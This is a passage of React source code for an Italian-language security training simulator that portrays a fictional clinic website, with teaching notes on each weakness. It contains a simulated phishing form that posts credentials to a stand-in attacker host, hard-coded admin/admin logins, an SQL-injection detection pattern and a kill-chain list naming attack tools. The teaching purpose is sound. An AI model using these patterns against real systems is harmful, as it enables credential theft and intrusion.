                  Questo portale era un <strong>clone phishing</strong> su <code>login.santavenera-portal.org</code> (non <code>santavenera.lab</code>)!
                </div>
                <pre style={{ margin: '0 0 8px', padding: 7, background: '#1e293b', color: '#f8fafc', borderRadius: 4, fontSize: '0.64rem', overflowX: 'auto' }}>
{`POST https://drop.red-ops.net/harvest.php
email=${phishUser || 'operatore@santavenera.lab'}&password=${phishPass || '••••••••'}`}
                </pre>
                <div style={{ fontSize: '0.67rem', color: '#7f1d1d', marginBottom: 8 }}>
                  <strong>Come riconoscerlo prima:</strong> controlla il dominio nella barra indirizzi, clicca il lucchetto TLS (certificato emesso 2 giorni fa!) o apri <code>&lt;/&gt; DevTools</code> → Sorgente HTML.
                </div>
                <button
                  type="button"
                  onClick={() => {
                    setPhishCaptured(false);
                    onNavigate('https://www.santavenera.lab/admin');
                  }}
                  style={primaryBtnStyle}
                >
                  Vai al portale autentico (santavenera.lab) →
                </button>
              </div>
            ) : (
              <>
                <div style={{ fontWeight: 800, fontSize: '0.88rem', color: '#0f3d5e', marginBottom: 4 }}>
                  Verifica richiesta — Turni Dicembre 2026
                </div>
                <p style={{ margin: '0 0 12px', fontSize: '0.71rem', color: '#475569', lineHeight: 1.4 }}>
                  La tua sessione aziendale è scaduta. Inserisci le credenziali della clinica per confermare la disponibilità in reparto.
                </p>
                <form
                  onSubmit={(ev) => {
                    ev.preventDefault();
                    setPhishCaptured(true);
                    onNetEvent?.({
                      method: 'POST',
                      host: 'drop.red-ops.net',
                      path: '/harvest.php',
                      status: 200,
                      type: 'xhr',
                      size: '0.3 KB',
                      durationMs: 92,
                      resHeaders: { 'Content-Type': 'application/json', Server: 'nginx/1.24 (Evilginx2)', 'X-Captured': 'credentials' },
                    });
                  }}
                  style={{ display: 'flex', flexDirection: 'column', gap: 9 }}
                >
                  <label style={{ fontSize: '0.69rem', fontWeight: 600, color: '#334155' }}>
                    Email aziendale
                    <input
                      value={phishUser}
                      onChange={(ev) => setPhishUser(ev.target.value)}
                      placeholder="nome.cognome@santavenera.lab"
                      style={inputStyle}
                    />
                  </label>
                  <label style={{ fontSize: '0.69rem', fontWeight: 600, color: '#334155' }}>
                    Password
                    <input
                      type="password"
                      value={phishPass}
                      onChange={(ev) => setPhishPass(ev.target.value)}
                      placeholder="••••••••"
                      style={inputStyle}
                    />
                  </label>
                  <button type="submit" style={{ ...primaryBtnStyle, padding: '7px 12px', width: '100%' }}>
                    Accedi e conferma turno
                  </button>
                </form>
                <div style={{ marginTop: 10, fontSize: '0.63rem', color: '#64748b', textAlign: 'center' }}>
                  Problemi di accesso? Contatta l&apos;Helpdesk IT (int. 402)
                </div>
                {noteOn && (
                  <div style={noteBoxStyle}>
                    <strong>INDIZIO DIDATTICO:</strong> Guarda bene la barra degli indirizzi (<code>login.santavenera-portal.org</code>) e clicca il lucchetto TLS o <strong>&lt;/&gt; DevTools</strong> per scoprire dove invia davvero il form!
                  </div>
                )}
              </>
            )}
          </div>
        </main>
      </div>
    );
  }

  // ---------------- WORDPRESS LOGIN (/wp-login.php) ----------------
  if (route === 'wp_admin') {
    return (
      <div style={{ background: '#f0f0f1', minHeight: '100%', padding: 18, fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif', color: '#3c434a', display: 'flex', flexDirection: 'column', alignItems: 'center' }}>
        <div style={{ width: 46, height: 46, borderRadius: '50%', background: '#2271b1', color: '#fff', display: 'grid', placeItems: 'center', fontWeight: 900, fontSize: '1.35rem', marginBottom: 10, fontFamily: 'Georgia, serif' }}>
          W
        </div>
        <div style={{ fontSize: '0.72rem', color: '#646970', marginBottom: 10 }}>Clinica Santa Venera — CMS WordPress 6.4.1</div>

        <div style={{ background: '#fff', border: '1px solid #c3c4c7', padding: 16, width: '100%', maxWidth: 310, boxShadow: '0 1px 3px rgba(0,0,0,0.04)' }}>
          {loginState === 'ok' ? (
            <div style={{ fontSize: '0.72rem', lineHeight: 1.45 }}>
              <div style={{ background: '#fef2f2', borderLeft: '4px solid #d63638', padding: '7px 9px', marginBottom: 10 }}>
                <strong style={{ color: '#b32d2e' }}>Dashboard WordPress compromessa (admin)!</strong>
                <div style={{ marginTop: 3 }}>Plugin attivo: <code>clinic-booking-pro 1.4.2</code> (CVE-2024-3819 — upload file / Web Shell <code>K5-01</code>).</div>
              </div>
              <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/backup')} style={primaryBtnStyle}>
                  Esplora /backup/
                </button>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/api/v1/status')} style={secondaryBtnStyle}>
                  API Status
                </button>
              </div>
            </div>
          ) : (
            <form
              onSubmit={(ev) => {
                ev.preventDefault();
                const u = loginUser.trim().toLowerCase();
                const p = loginPass.trim();
                const ok = u === 'admin' && (p === 'admin' || p === 'password');
                setLoginState(ok ? 'ok' : 'err');
                onNetEvent?.({
                  method: 'POST',
                  host,
                  path: '/wp-login.php',
                  status: ok ? 302 : 200,
                  type: 'document',
                  size: ok ? '0.4 KB' : '3.1 KB',
                  durationMs: 118,
                  resHeaders: {
                    ...STD_HEADERS,
                    'X-Generator': 'WordPress 6.4.1',
                    ...(ok ? { Location: '/wp-admin/', 'Set-Cookie': 'wordpress_logged_in=admin|1796580000|a9f1c; path=/' } : {}),
                  },
                });
              }}
              style={{ display: 'flex', flexDirection: 'column', gap: 9 }}
            >
              {loginState === 'err' && (
                <div style={{ borderLeft: '4px solid #d63638', background: '#fff', boxShadow: '0 1px 1px rgba(0,0,0,0.08)', padding: '6px 8px', fontSize: '0.68rem' }}>
                  <strong>Errore:</strong> la password inserita per l&apos;utente <strong>{loginUser || 'admin'}</strong> non è corretta.
                </div>
              )}
              <label style={{ fontSize: '0.7rem' }}>
                Nome utente o indirizzo email
                <input value={loginUser} onChange={(e) => setLoginUser(e.target.value)} placeholder="admin" style={inputStyle} />
              </label>
              <label style={{ fontSize: '0.7rem' }}>
                Password
                <input type="password" value={loginPass} onChange={(e) => setLoginPass(e.target.value)} placeholder="••••••••" style={inputStyle} />
              </label>
              <button type="submit" style={{ background: '#2271b1', color: '#fff', border: '1px solid #2271b1', borderRadius: 3, padding: '6px 12px', fontSize: '0.74rem', fontWeight: 600, cursor: 'pointer' }}>
                Accedi
              </button>
            </form>
          )}
        </div>
        <div style={{ marginTop: 10, fontSize: '0.68rem' }}>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={linkBtnStyle}>
            ← Torna a Clinica Santa Venera
          </button>
        </div>
        {noteOn && (
          <div style={{ ...noteBoxStyle, maxWidth: 340 }}>
            <strong>NOTA DIDATTICA (WPScan / K1-11 &amp; K4-03):</strong> Apri <strong>&lt;/&gt; DevTools → Elements</strong> per vedere la versione del plugin <code>clinic-booking-pro 1.4.2</code> esposta nell&apos;HTML.
          </div>
        )}
      </div>
    );
  }

  // ---------------- JSON API VIEWER (/api/v1/status) ----------------
  if (route === 'api_status') {
    const meta = getPageMeta(url);
    return (
      <div style={{ background: '#0f172a', color: '#e2e8f0', minHeight: '100%', padding: 12, fontFamily: 'var(--font-mono)', fontSize: '0.72rem' }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', borderBottom: '1px solid #334155', paddingBottom: 6, marginBottom: 10, fontFamily: 'system-ui, sans-serif' }}>
          <div>
            <span style={{ background: '#16a34a', color: '#fff', padding: '1px 6px', borderRadius: 3, fontSize: '0.62rem', fontWeight: 700, marginRight: 6 }}>200 OK</span>
            <strong style={{ fontSize: '0.74rem', color: '#f8fafc' }}>application/json</strong>
          </div>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={{ ...secondaryBtnStyle, fontSize: '0.65rem', padding: '2px 8px' }}>
            ← Portale
          </button>
        </div>
        <pre style={{ margin: 0, whiteSpace: 'pre-wrap', lineHeight: 1.55, color: '#93c5fd' }}>{meta.htmlSource}</pre>
        <div style={{ display: 'flex', gap: 6, flexWrap: 'wrap', marginTop: 12 }}>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/wp-login.php')} style={primaryBtnStyle}>
            Apri /wp-login.php →
          </button>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/backup')} style={secondaryBtnStyle}>
            Apri /backup/ →
          </button>
        </div>
        {noteOn && (
          <div style={noteBoxStyle}>
            <strong>NOTA DIDATTICA (Information Disclosure):</strong> Un endpoint di diagnostica lasciato pubblico con <code>debug_mode: true</code> rivela versioni software, IP interno del DB e percorso dei backup.
          </div>
        )}
      </div>
    );
  }

  // ---------------- PDF VIEWER ----------------
  if (route === 'doc_org' || route === 'doc_turni') {
    const isOrg = route === 'doc_org';
    return (
      <div style={{ background: '#2b2d30', minHeight: '100%', display: 'flex', flexDirection: 'column', fontFamily: 'system-ui, sans-serif' }}>
        <div style={{ background: '#1e1f22', color: '#e8eaed', padding: '6px 12px', display: 'flex', justifyContent: 'space-between', alignItems: 'center', fontSize: '0.68rem', borderBottom: '1px solid #3c3f41' }}>
          <span>📄 {isOrg ? 'organigramma_2026.pdf' : 'turni_reparto_nov.pdf'} · Pagina 1 / 1 · 100%</span>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={{ ...secondaryBtnStyle, fontSize: '0.64rem', padding: '2px 8px' }}>
            Portale Clinica
          </button>
        </div>
        <div style={{ padding: 14, flex: 1 }}>
          <div style={{ background: '#fff', color: '#1f2328', padding: 16, borderRadius: 2, boxShadow: '0 6px 20px rgba(0,0,0,0.45)', fontSize: '0.74rem', lineHeight: 1.55, maxWidth: 460, margin: '0 auto' }}>
            {isOrg ? (
              <>
                <div style={{ borderBottom: '2px solid #0f3d5e', paddingBottom: 6, marginBottom: 10 }}>
                  <strong style={{ color: '#0f3d5e', fontSize: '0.9rem' }}>CLINICA SANTA VENERA — ORGANIGRAMMA 2026</strong>
                  <div style={{ fontSize: '0.65rem', color: '#57606a' }}>Documento interno (indicizzato per errore in /docs/)</div>
                </div>
                <p style={{ margin: '0 0 6px' }}><strong>Direttore Sanitario:</strong> Dott. Antonio Ferri — <code>primario@santavenera.lab</code></p>
                <p style={{ margin: '0 0 6px' }}><strong>Responsabile IT:</strong> Ing. Marco Rinaldi — <code>m.rinaldi@santavenera.lab</code></p>
                <p style={{ margin: '0 0 6px' }}><strong>Helpdesk &amp; Reset Password:</strong> <code>helpdesk@santavenera.lab</code> (int. 402)</p>
                <p style={{ margin: '0 0 10px' }}>
                  <strong>Accesso remoto staff:</strong> <code>vpn.santavenera.lab</code> ·{' '}
                  <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/admin')} style={linkBtnStyle}>
                    Apri Area Dipendenti →
                  </button>
                </p>
                {noteOn && (
                  <div style={noteBoxStyle}>
                    <strong>NOTA DIDATTICA (Google Dorks / K1-01):</strong> Un PDF interno indicizzato consegna nomi, email aziendali e server interni senza toccare la rete della clinica.
                  </div>
                )}
              </>
            ) : (
              <>
                <div style={{ borderBottom: '2px solid #0f3d5e', paddingBottom: 6, marginBottom: 10 }}>
                  <strong style={{ color: '#0f3d5e', fontSize: '0.9rem' }}>TURNI DI REPARTO — NOVEMBRE 2026</strong>
                  <div style={{ fontSize: '0.65rem', color: '#57606a' }}>Corsia B · Accettazione · Reparto Diagnostica</div>
                </div>
                <p style={{ margin: '0 0 6px' }}><strong>Corsia B (notte 22:00–06:00):</strong> 1 infermiere di turno, accesso con badge magnetico porta est.</p>
                <p style={{ margin: '0 0 6px' }}><strong>Accettazione — Sportello 3:</strong> postazione PC condivisa (utente <code>operatore</code>).</p>
                <p style={{ margin: '0 0 10px' }}>
                  <strong>Archivio Backup:</strong>{' '}
                  <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/backup')} style={linkBtnStyle}>
                    /backup/ →
                  </button>
                </p>
                {noteOn && (
                  <div style={noteBoxStyle}>
                    <strong>NOTA DIDATTICA (OSINT / Fisica):</strong> Orari notturni e postazioni condivise agevolano attacchi fisici (USB drop, tailgating) o phishing mirato.
                  </div>
                )}
              </>
            )}
          </div>
        </div>
      </div>
    );
  }

  // ---------------- ROBOTS.TXT ----------------
  if (route === 'robots') {
    return (
      <div style={{ padding: 14, fontFamily: 'var(--font-mono)', fontSize: '0.74rem', color: '#1f2328', background: '#fff', minHeight: '100%' }}>
        <div style={{ color: '#57606a', marginBottom: 8 }}># https://www.santavenera.lab/robots.txt</div>
        <div>User-agent: *</div>
        {[
          ['/admin/', 'https://www.santavenera.lab/admin'],
          ['/backup/', 'https://www.santavenera.lab/backup'],
          ['/wp-admin/', 'https://www.santavenera.lab/wp-login.php'],
          ['/api/v1/status', 'https://www.santavenera.lab/api/v1/status'],
          ['/referti/', 'https://www.santavenera.lab/referti'],
        ].map(([label, target]) => (
          <div key={label}>
            Disallow:{' '}
            <button type="button" onClick={() => onNavigate(target)} style={linkBtnStyle}>
              {label}
            </button>
          </div>
        ))}
        {noteOn && (
          <div style={noteBoxStyle}>
            <strong>NOTA DIDATTICA (OSINT / K1-10):</strong> <code>robots.txt</code> elenca le cartelle da nascondere ai motori di ricerca, ma un attaccante lo legge per primo per trovare pannelli e backup!
          </div>
        )}
      </div>
    );
  }

  // ---------------- APACHE INDEX OF /BACKUP/ ----------------
  if (route === 'backup') {
    const openBackup = (kind: string, filename: string, size: string) => {
      setBackupFile(kind);
      onNetEvent?.({
        method: 'GET',
        host,
        path: `/backup/${filename}`,
        status: 200,
        type: 'fetch',
        size,
        durationMs: 44,
        resHeaders: { ...STD_HEADERS, 'Content-Type': 'application/octet-stream' },
      });
    };
    return (
      <div style={{ padding: 14, fontFamily: 'var(--font-mono)', fontSize: '0.73rem', color: '#1f2328', background: '#fff', minHeight: '100%' }}>
        <h3 style={{ margin: '0 0 8px', fontSize: '1rem', fontFamily: 'Georgia, serif' }}>Index of /backup/</h3>
        <table style={{ width: '100%', borderCollapse: 'collapse', fontSize: '0.7rem' }}>
          <thead>
            <tr style={{ textAlign: 'left', borderBottom: '1px solid #d0d7de', color: '#57606a' }}>
              <th style={{ paddingBottom: 4 }}>Name</th>
              <th style={{ paddingBottom: 4 }}>Last modified</th>
              <th style={{ paddingBottom: 4 }}>Size</th>
            </tr>
          </thead>
          <tbody>
            <tr>
              <td style={{ padding: '4px 0' }}>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={linkBtnStyle}>
                  📁 Parent Directory
                </button>
              </td>
              <td>—</td>
              <td>-</td>
            </tr>
            <tr>
              <td style={{ padding: '4px 0' }}>
                <button type="button" onClick={() => openBackup('ehr_dump', 'ehr_dump_2026.sql.gz', '4.2 MB')} style={linkBtnStyle}>
                  🗜 ehr_dump_2026.sql.gz
                </button>
              </td>
              <td>2026-11-30 03:12</td>
              <td>4.2M</td>
            </tr>
            <tr>
              <td style={{ padding: '4px 0' }}>
                <button type="button" onClick={() => openBackup('config', 'config.php.bak', '2.1 KB')} style={linkBtnStyle}>
                  📄 config.php.bak
                </button>
              </td>
              <td>2026-10-14 18:45</td>
              <td>2.1K</td>
            </tr>
            <tr>
              <td style={{ padding: '4px 0' }}>
                <button type="button" onClick={() => openBackup('turni', 'turni_reparto_2026.pdf', '310 KB')} style={linkBtnStyle}>
                  📕 turni_reparto_2026.pdf
                </button>
              </td>
              <td>2026-12-01 08:00</td>
              <td>310K</td>
            </tr>
          </tbody>
        </table>
        <hr style={{ border: 0, borderTop: '1px solid #d0d7de', margin: '10px 0 6px' }} />
        <div style={{ fontStyle: 'italic', fontSize: '0.65rem', color: '#57606a' }}>Apache/2.4.69 (Debian) Server at {host} Port 443</div>

        {backupFile && (
          <div style={{ marginTop: 10, padding: 10, background: '#f6f8fa', border: '1px solid #d0d7de', borderRadius: 4 }}>
            {backupFile === 'ehr_dump' && (
              <>
                <div style={{ fontWeight: 700, color: '#cf222e', marginBottom: 4 }}>Anteprima ehr_dump_2026.sql.gz</div>
                <pre style={{ margin: 0, whiteSpace: 'pre-wrap', fontSize: '0.67rem' }}>
{`-- MySQL dump Clinica Santa Venera (FITTIZIO)
INSERT INTO utenti VALUES (1, 'admin', 'admin', 'Amministratore');
INSERT INTO pazienti VALUES (101, 'Rossi Mario', 'Cardiologia');
INSERT INTO pazienti VALUES (102, 'Bianchi Giulia', 'Radiologia');`}
                </pre>
              </>
            )}
            {backupFile === 'config' && (
              <>
                <div style={{ fontWeight: 700, color: '#cf222e', marginBottom: 4 }}>Anteprima config.php.bak</div>
                <pre style={{ margin: 0, whiteSpace: 'pre-wrap', fontSize: '0.67rem' }}>
{`<?php
$DB_HOST = "172.18.0.3";
$DB_USER = "ehr_app";
$ADMIN_DEFAULT = "admin / admin"; // TODO: cambiare in produzione!`}
                </pre>
              </>
            )}
            {backupFile === 'turni' && (
              <div style={{ fontSize: '0.72rem', fontFamily: 'system-ui, sans-serif' }}>
                <strong>turni_reparto_2026.pdf:</strong> Elenco turni personale — contiene email interne (<code>primario@santavenera.lab</code>, <code>helpdesk@santavenera.lab</code>).
              </div>
            )}
          </div>
        )}

        {noteOn && (
          <div style={noteBoxStyle}>
            <strong>NOTA DIDATTICA (MITRE T1083 / K1-10):</strong> Il <em>Directory Listing</em> attivo su Apache espone file di backup dimenticati. La difesa Blue Team (<code>BP-02 Hardening</code>) disattiva <code>Options Indexes</code>.
          </div>
        )}
      </div>
    );
  }

  // ---------------- MITRE ATT&CK ----------------
  if (route === 'mitre') {
    const fasi = [
      { f: '1. Reconnaissance', t: 'TA0043 · T1595 Active Scanning', cmd: 'nmap -sn / nmap -A / Google Dorks' },
      { f: '2. Weaponization', t: 'TA0042 · T1587 Develop Capabilities', cmd: 'msfconsole / payload / clone phishing' },
      { f: '3. Delivery', t: 'TA0001 · T1566 Phishing / Web', cmd: 'Spearphishing / endpoint HTTP' },
      { f: '4. Exploitation', t: 'TA0002 · T1190 Exploit Public App', cmd: 'SQLi / WP Plugin / Credential Stuffing' },
      { f: '5. Installation', t: 'TA0003 · T1505 / T1550.004 / T1621', cmd: 'Web Shell / OAuth Hijack / MFA Fatigue' },
      { f: '6. Command & Control', t: 'TA0011 · T1071 / T1102.002', cmd: 'Beacon HTTPS / Cloud Webhook / Bot API' },
      { f: '7. Actions on Objectives', t: 'TA0040 · T1486 / T1041 Exfil & Impact', cmd: 'Esfiltrazione / Alterazione / Ransomware' },
    ];
    return (
      <div style={{ padding: 14, fontFamily: 'system-ui, sans-serif', fontSize: '0.76rem', color: '#1f2328', background: '#fff', minHeight: '100%' }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', marginBottom: 10, paddingBottom: 6, borderBottom: '2px solid #c63628' }}>
          <strong style={{ color: '#c63628', fontSize: '0.9rem' }}>MITRE ATT&amp;CK® · Enterprise Reference</strong>
          <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={linkBtnStyle}>
            ← Torna alla Clinica
          </button>
        </div>
        <div style={{ display: 'flex', flexDirection: 'column', gap: 6 }}>
          {fasi.map((x) => (
            <div key={x.f} style={{ padding: '6px 9px', background: '#f8fafc', border: '1px solid #e2e8f0', borderLeft: '3px solid #c63628', borderRadius: 4 }}>
              <div style={{ fontWeight: 700 }}>{x.f}</div>
              <div style={{ color: '#475569', fontSize: '0.69rem' }}>{x.t}</div>
              <div style={{ fontFamily: 'var(--font-mono)', fontSize: '0.66rem', color: '#0369a1', marginTop: 2 }}>{x.cmd}</div>
            </div>
          ))}
        </div>
      </div>
    );
  }

  // ---------------- APACHE 404 ----------------
  if (route === 'notfound_404') {
    return (
      <div style={{ padding: 18, fontFamily: 'Georgia, serif', color: '#1f2328', background: '#fff', minHeight: '100%' }}>
        <h2 style={{ margin: '0 0 8px', fontSize: '1.25rem' }}>Not Found</h2>
        <p style={{ fontSize: '0.82rem', margin: '0 0 10px' }}>
          The requested URL <code>{path}</code> was not found on this server.
        </p>
        <hr style={{ border: 0, borderTop: '1px solid #d0d7de', margin: '10px 0' }} />
        <div style={{ fontStyle: 'italic', fontSize: '0.72rem', color: '#57606a', marginBottom: 14 }}>
          Apache/2.4.69 (Debian) Server at {host} Port 443
        </div>
        <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={primaryBtnStyle}>
          ← Torna alla home di Clinica Santa Venera
        </button>
      </div>
    );
  }

  // ---------------- FIREFOX NXDOMAIN ----------------
  if (route === 'unreachable') {
    return (
      <div style={{ padding: 22, fontFamily: 'system-ui, sans-serif', color: '#15141a', background: '#f9f9fb', minHeight: '100%' }}>
        <div style={{ maxWidth: 420, margin: '10px auto' }}>
          <div style={{ fontSize: '1.6rem', marginBottom: 6 }}>🌐</div>
          <h3 style={{ margin: '0 0 8px', fontSize: '1rem', fontWeight: 700 }}>Impossibile contattare il server</h3>
          <p style={{ fontSize: '0.76rem', color: '#5b5b66', margin: '0 0 8px', lineHeight: 1.5 }}>
            Non è stato possibile connettersi al server <strong>{host}</strong>. Se l&apos;indirizzo è corretto, verifica che l&apos;host appartenga alla rete interna del laboratorio.
          </p>
          <div style={{ fontFamily: 'var(--font-mono)', fontSize: '0.67rem', color: '#64748b', background: '#eef0f4', padding: '5px 8px', borderRadius: 4, marginBottom: 14 }}>
            DNS_PROBE_FINISHED_NXDOMAIN · Docker lab (internal: true)
          </div>
          <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
            <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/')} style={primaryBtnStyle}>
              Clinica Santa Venera
            </button>
            <button type="button" onClick={() => onNavigate('about:newtab')} style={secondaryBtnStyle}>
              Apri Ricerca OSINT
            </button>
          </div>
        </div>
      </div>
    );
  }

  // ---------------- PORTALE OSPEDALIERO MODERNO "CLINICA SANTA VENERA" ----------------
  const isSqliInput = (q: string) => /('\s*or\s+|or\s+1\s*=\s*1|union\s+select|--|\/\*)/i.test(q);
  const isSyntaxErrorSqli = (q: string) => q.includes("'") && !isSqliInput(q);
  const refertiResult =
    refertoSubmitted === null || isSyntaxErrorSqli(refertoSubmitted)
      ? []
      : isSqliInput(refertoSubmitted)
        ? REFERTI_DB
        : REFERTI_DB.filter((r) => r.id === refertoSubmitted.trim() || r.codice.toLowerCase() === refertoSubmitted.trim().toLowerCase());

  return (
    <div style={{ fontFamily: 'system-ui, -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif', color: '#0f172a', background: '#f8fafc', minHeight: '100%', display: 'flex', flexDirection: 'column' }}>
      {/* Top utility strip */}
      <div style={{ background: '#08253b', color: '#cbd5e1', padding: '4px 14px', fontSize: '0.61rem', display: 'flex', justifyContent: 'space-between', flexWrap: 'wrap', gap: 6 }}>
        <span>📍 Via Appia 142, Bari · Accreditata SSN</span>
        <span>📞 CUP: <strong style={{ color: '#fff' }}>080-555-0199</strong> · Emergenze H24</span>
      </div>

      {/* Main Header */}
      <header style={{ background: '#fff', borderBottom: '1px solid #e2e8f0', padding: '9px 14px' }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
          <button
            type="button"
            onClick={() => onNavigate('https://www.santavenera.lab/')}
            style={{ background: 'none', border: 0, cursor: 'pointer', padding: 0, display: 'flex', alignItems: 'center', gap: 8, textAlign: 'left' }}
          >
            <span style={{ width: 28, height: 28, borderRadius: 7, background: 'linear-gradient(135deg, #0ea5e9, #0f3d5e)', color: '#fff', display: 'grid', placeItems: 'center', fontWeight: 900, fontSize: '0.95rem' }}>
              ✚
            </span>
            <div>
              <div style={{ fontWeight: 800, fontSize: '0.88rem', color: '#0f3d5e', lineHeight: 1.1 }}>CLINICA SANTA VENERA</div>
              <div style={{ fontSize: '0.6rem', color: '#64748b' }}>Poliambulatorio · Diagnostica · Portale Pazienti</div>
            </div>
          </button>
          <button
            type="button"
            onClick={() => onNavigate('https://www.santavenera.lab/referti')}
            style={{ ...primaryBtnStyle, borderRadius: 16, fontSize: '0.67rem', padding: '4px 11px' }}
          >
            Ritira Referti
          </button>
        </div>
        <nav style={{ display: 'flex', gap: 4, flexWrap: 'wrap', marginTop: 8, borderTop: '1px solid #f1f5f9', paddingTop: 6 }}>
          {SITE_NAV.map((n) => {
            const active = route === n.key;
            return (
              <button
                key={n.key}
                type="button"
                onClick={() => onNavigate(n.url)}
                style={{
                  background: active ? '#e0f2fe' : 'transparent',
                  color: active ? '#0369a1' : '#334155',
                  border: 0,
                  borderBottom: active ? '2px solid #0284c7' : '2px solid transparent',
                  borderRadius: '4px 4px 0 0',
                  padding: '3px 8px',
                  fontSize: '0.69rem',
                  fontWeight: active ? 700 : 500,
                  cursor: 'pointer',
                }}
              >
                {n.label}
              </button>
            );
          })}
        </nav>
      </header>

      {/* Main Content */}
      <main style={{ padding: 14, flex: 1, fontSize: '0.75rem', lineHeight: 1.45 }}>
        {route === 'home' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: 11 }}>
            {/* Clinical Hero */}
            <div style={{ background: 'linear-gradient(135deg, #0b3554 0%, #0e5a8a 60%, #0284c7 100%)', color: '#fff', borderRadius: 8, padding: '14px 15px', boxShadow: '0 4px 14px rgba(14,90,138,0.22)' }}>
              <div style={{ fontSize: '0.62rem', textTransform: 'uppercase', letterSpacing: '0.08em', color: '#bae6fd', fontWeight: 700, marginBottom: 4 }}>
                Servizi Digitali Sanitari
              </div>
              <div style={{ fontWeight: 800, fontSize: '0.96rem', marginBottom: 5 }}>
                La tua salute online: referti, prenotazioni e specialisti
              </div>
              <p style={{ margin: '0 0 10px', fontSize: '0.72rem', color: '#e0f2fe' }}>
                Scarica gli esiti di laboratorio in 24 ore, prenota una visita specialistica senza attese o accedi al portale riservato del personale.
              </p>
              <div style={{ display: 'flex', gap: 7, flexWrap: 'wrap' }}>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/referti')} style={{ background: '#fff', color: '#0f3d5e', border: 0, borderRadius: 5, padding: '5px 11px', fontSize: '0.7rem', fontWeight: 700, cursor: 'pointer' }}>
                  Area Referti Online
                </button>
                <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/admin')} style={{ background: 'rgba(255,255,255,0.16)', color: '#fff', border: '1px solid rgba(255,255,255,0.35)', borderRadius: 5, padding: '5px 10px', fontSize: '0.7rem', fontWeight: 600, cursor: 'pointer' }}>
                  SSO Personale
                </button>
              </div>
            </div>

            {/* Trust KPI strip */}
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(3, 1fr)', gap: 7 }}>
              {[
                ['12', 'Reparti attivi'],
                ['24h', 'Referti digitali'],
                ['H24', 'Pronto Soccorso'],
              ].map(([val, lbl]) => (
                <div key={lbl} style={{ ...cardStyle, textAlign: 'center', padding: '7px 6px' }}>
                  <div style={{ fontWeight: 800, fontSize: '0.92rem', color: '#0369a1' }}>{val}</div>
                  <div style={{ fontSize: '0.62rem', color: '#64748b' }}>{lbl}</div>
                </div>
              ))}
            </div>

            {/* Booking + Notices */}
            <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fit, minmax(175px, 1fr))', gap: 9 }}>
              <div style={cardStyle}>
                <strong style={{ color: '#0f3d5e', fontSize: '0.76rem' }}>Prenotazione rapida</strong>
                <div style={{ fontSize: '0.66rem', color: '#64748b', margin: '3px 0 7px' }}>Seleziona la visita specialistica</div>
                <select
                  value={bookingSpec}
                  onChange={(e) => {
                    setBookingSpec(e.target.value);
                    setBookingSent(false);
                  }}
                  style={{ ...inputStyle, marginTop: 0, marginBottom: 7, fontSize: '0.69rem' }}
                >
                  <option>Cardiologia</option>
                  <option>Radiologia &amp; RMN</option>
                  <option>Laboratorio Analisi</option>
                  <option>Ortopedia</option>
                </select>
                <button
                  type="button"
                  onClick={() => {
                    setBookingSent(true);
                    onNetEvent?.({
                      method: 'POST',
                      host,
                      path: '/api/v1/prenotazioni',
                      status: 201,
                      type: 'xhr',
                      size: '0.5 KB',
                      durationMs: 64,
                      resHeaders: { ...STD_HEADERS, 'Content-Type': 'application/json' },
                    });
                  }}
                  style={{ ...primaryBtnStyle, width: '100%' }}
                >
                  {bookingSent ? `✓ Prenotato (${bookingSpec})` : 'Richiedi appuntamento'}
                </button>
              </div>

              <div style={cardStyle}>
                <strong style={{ color: '#0f3d5e', fontSize: '0.76rem' }}>Avvisi &amp; Comunicazioni IT</strong>
                <ul style={{ margin: '6px 0 0', paddingLeft: 15, fontSize: '0.67rem', color: '#475569', display: 'flex', flexDirection: 'column', gap: 4 }}>
                  <li>
                    Manutenzione portale CMS (<code>WordPress 6.4.1</code>) prevista il 15/12.
                  </li>
                  <li>
                    Accesso VPN remoto personale attivo su <code>vpn.santavenera.lab</code>.
                  </li>
                  <li>
                    Stato servizi:{' '}
                    <button type="button" onClick={() => onNavigate('https://www.santavenera.lab/api/v1/status')} style={linkBtnStyle}>
                      /api/v1/status
                    </button>
                  </li>
                </ul>
              </div>
            </div>
          </div>
        )}

        {route === 'reparti' && (
          <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
            <h3 style={{ margin: 0, fontSize: '0.88rem', color: '#0f3d5e' }}>Reparti &amp; Unità Operative</h3>
            {[
              ['Cardiologia', 'Dott. A. Ferri', 'Piano 2 · Ala Nord · ECG, Ecocardiografia, Referti online'],
              ['Radiologia & Diagnostica', 'Dott.ssa S. Greco', 'Piano -1 · Server immagini DICOM su rete interna clinica'],
              ['Laboratorio Analisi', 'Dott. L. Moretti', 'Piano 0 · Prelievi 07:30–10:30 · Codici referto 101–104'],
              ['Pronto Soccorso', 'Equipe H24', 'Ingresso Est · Terminali collegati al database cartelle EHR'],
            ].map(([nome, head, desc]) => (
              <div key={nome} style={{ ...cardStyle, display: 'flex', justifyContent: 'space-between', alignItems: 'center', gap: 8 }}>
                <div>
                  <strong style={{ color: '#0f172a' }}>{nome}</strong>{' '}
